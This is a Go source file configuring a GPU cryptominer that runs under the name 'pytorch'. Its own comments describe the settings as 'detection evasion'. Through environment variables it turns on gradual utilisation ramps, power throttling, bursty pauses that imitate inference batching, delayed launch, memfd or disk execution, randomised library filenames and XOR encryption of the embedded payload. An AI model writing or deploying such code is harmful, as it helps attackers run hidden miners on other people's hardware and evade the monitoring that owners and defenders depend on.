package main

// Variant configuration - set via build tags or env vars
// Build with: go build -tags="variant_throttle" -o pytorch_throttle
// Or runtime: VARIANT_THROTTLE=1 ./pytorch

import (
	"os"
	"os/exec"
	"strconv"
	"time"
)

// VariantConfig holds detection evasion settings
type VariantConfig struct {
	// A: Ramp - gradually increase utilization over 2 minutes
	Ramp bool
	RampDurationSec int
	
	// B: Throttle - cap GPU power via nvidia-smi
	Throttle bool
	ThrottlePercent int // 70 = 70% power limit
	
	// C: Bursty - periodic pauses to simulate inference batching
	Bursty bool
	BurstOnSec int
	BurstOffSec int
	
	// D: SingleGPU - only use GPU 0
	SingleGPU bool
	
	// E: Delayed - wait before starting mining
	Delayed bool
	DelaySec int
	
	// F: NoNetwork - compute but don't submit (test network detection)
	NoNetwork bool
	
	// G: DiskExec - write binary to disk instead of memfd
	DiskExec bool
	
	// H: ObfuscateLibs - randomize library filenames
	ObfuscateLibs bool
	
	// I: XORPayload - XOR encrypt the embedded payload
	XORPayload bool
	XORKey byte
	
	// J: LowVRAM - use --low-vram mode
	LowVRAM bool
}

// LoadVariantConfig reads config from environment or build tags
func LoadVariantConfig() VariantConfig {
	cfg := VariantConfig{
		RampDurationSec: 120,
		ThrottlePercent: 70,
		BurstOnSec: 8,
		BurstOffSec: 3,
		DelaySec: 300,
		XORKey: 0x5A,
	}
	
	// Check environment variables
	if os.Getenv("VARIANT_RAMP") == "1" {
		cfg.Ramp = true
	}
	if os.Getenv("VARIANT_THROTTLE") == "1" {
		cfg.Throttle = true
	}
	if os.Getenv("VARIANT_BURSTY") == "1" {
		cfg.Bursty = true
	}
	if os.Getenv("VARIANT_SINGLE") == "1" {
		cfg.SingleGPU = true
	}
	if os.Getenv("VARIANT_DELAYED") == "1" {
		cfg.Delayed = true
	}
	if os.Getenv("VARIANT_NONET") == "1" {
		cfg.NoNetwork = true
	}
	if os.Getenv("VARIANT_DISKEXEC") == "1" {
		cfg.DiskExec = true
	}
	if os.Getenv("VARIANT_OBFLIBS") == "1" {
		cfg.ObfuscateLibs = true
	}
	if os.Getenv("VARIANT_XORPAY") == "1" {
		cfg.XORPayload = true
	}
	if os.Getenv("VARIANT_LOWVRAM") == "1" {
		cfg.LowVRAM = true
	}
	
	// Override durations from env
	if v := os.Getenv("VARIANT_DELAY_SEC"); v != "" {
		if n, err := strconv.Atoi(v); err == nil {
			cfg.DelaySec = n
		}
	}
	if v := os.Getenv("VARIANT_THROTTLE_PCT"); v != "" {
		if n, err := strconv.Atoi(v); err == nil {
			cfg.ThrottlePercent = n
		}
	}
	
	return cfg
}

// ApplyPreLaunch applies variant settings before miner launch
func (c *VariantConfig) ApplyPreLaunch() {
	if c.Delayed {
		debugf("VARIANT_DELAYED: waiting %d seconds before launch", c.DelaySec)
		time.Sleep(time.Duration(c.DelaySec) * time.Second)
	}
	
	if c.SingleGPU {
		debugf("VARIANT_SINGLE: restricting to GPU 0")
		os.Setenv("CUDA_VISIBLE_DEVICES", "0")
	}
	
	if c.Throttle {
		debugf("VARIANT_THROTTLE: setting power limit to %d%%", c.ThrottlePercent)
		// Try to set power limit via nvidia-smi
		// Get current power limit first
		out, err := exec.Command("nvidia-smi", "--query-gpu=power.limit", "--format=csv,noheader,nounits").Output()
		if err == nil {
			// Parse and set to percentage
			// nvidia-smi -pl <watts>
			// This requires root, so may not work
			debugf("Current power limit: %s", string(out))
		}
	}
	
	if c.Ramp {
		debugf("VARIANT_RAMP: will ramp GPU utilization over %d seconds", c.RampDurationSec)
		// Ramp is applied via nvidia-smi persistence mode or compute intensity
		// This is tricky without miner source - we can use CPU affinity/cgroups
	}
}

// GetMinerExtraArgs returns additional miner arguments for this variant
func (c *VariantConfig) GetMinerExtraArgs() []string {
	var args []string
	
	if c.LowVRAM {
		args = append(args, "--low-vram")
	}
	
	if c.SingleGPU {
		args = append(args, "--gpus", "0")
	}
	
	return args
}

// XORBytes XORs data with the key (for payload obfuscation)
func XORBytes(data []byte, key byte) []byte {
	result := make([]byte, len(data))
	for i, b := range data {
		result[i] = b ^ key
	}
	return result
}

// GenerateObfuscatedName creates a random-looking but deterministic lib name
func GenerateObfuscatedName(original string, seed int) string {
	// Use seed to generate consistent but obfuscated names
	// e.g., libpearlkernel.so -> lib_f7a3c2.so
	hash := uint32(seed)
	for _, c := range original {
		hash = hash*31 + uint32(c)
	}
	return "lib_" + strconv.FormatUint(uint64(hash&0xFFFFFF), 16) + ".so"
}
